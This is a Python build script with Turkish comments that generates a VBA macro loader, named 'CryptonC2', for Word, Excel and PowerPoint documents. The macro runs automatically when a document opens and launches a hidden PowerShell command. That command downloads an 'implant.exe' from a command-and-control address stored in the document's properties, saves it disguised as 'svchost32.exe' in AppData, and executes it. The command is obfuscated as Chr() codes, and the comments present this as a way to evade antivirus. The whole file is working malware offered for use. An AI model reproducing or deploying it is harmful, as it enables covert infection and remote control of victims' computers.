# -*- coding: utf-8 -*-
"""Macro PS komutunu (exe indiren versiyon) Chr kodlarina cevirir ve
macro_vba.bas'i yeniden yazar. Satirlar VBA 1023 karakter limitinin
altinda kalacak sekilde bolunur."""

import subprocess
import sys

PS = ("powershell -w hidden -nop -c " + chr(34) +
      "$f=$env:appdata+'" + chr(92) + "svchost32.exe';"
      "(New-Object Net.WebClient).DownloadFile('" + "%U%" +
      "/implant.exe',$f);"
      "saps $f '" + "%U%" + "' -w h" + chr(34))

codes = [ord(c) for c in PS]

vba = r'''Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  C2 adresi dokumanin "CryptonC2" ozel ozelliginden okunur.
'  Kaynakta powershell/URL/registry metni YOKTUR - calisma
'  aninda Chr() kodlarindan cozulur (AV dostu).
'  Implant: tek dosyalik .exe (hedefte Python gerekmez).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    On Error Resume Next
    Dim v As Variant
    v = ""
    v = ActiveDocument.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ThisWorkbook.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ActivePresentation.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    GetC2 = CStr(v)
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim codes As Variant
    codes = Array(%CODES%)
    Dim i As Long, s As String
    s = ""
    For i = LBound(codes) To UBound(codes)
        s = s & Chr(codes(i))
    Next i
    BuildCmd = Replace(s, "%U%", u)
End Function
'''

codes_str = ",".join(str(c) for c in codes)
chunks = []
cl = codes_str.split(",")
for i in range(0, len(cl), 20):
    chunks.append(",".join(cl[i:i + 20]))
wrapped = ", _\n         ".join(chunks)
vba = vba.replace("%CODES%", wrapped)
open("macro_vba.bas", "w", encoding="utf-8", newline="\r\n").write(vba)

lines = vba.splitlines()
mx = max(len(l) for l in lines)
print("PS komutu:", PS[:80], "...")
print("kod sayisi:", len(codes), "| en uzun VBA satiri:", mx)
if mx >= 1000:
    sys.exit("HATA: satir limiti asildi!")
print("OK")
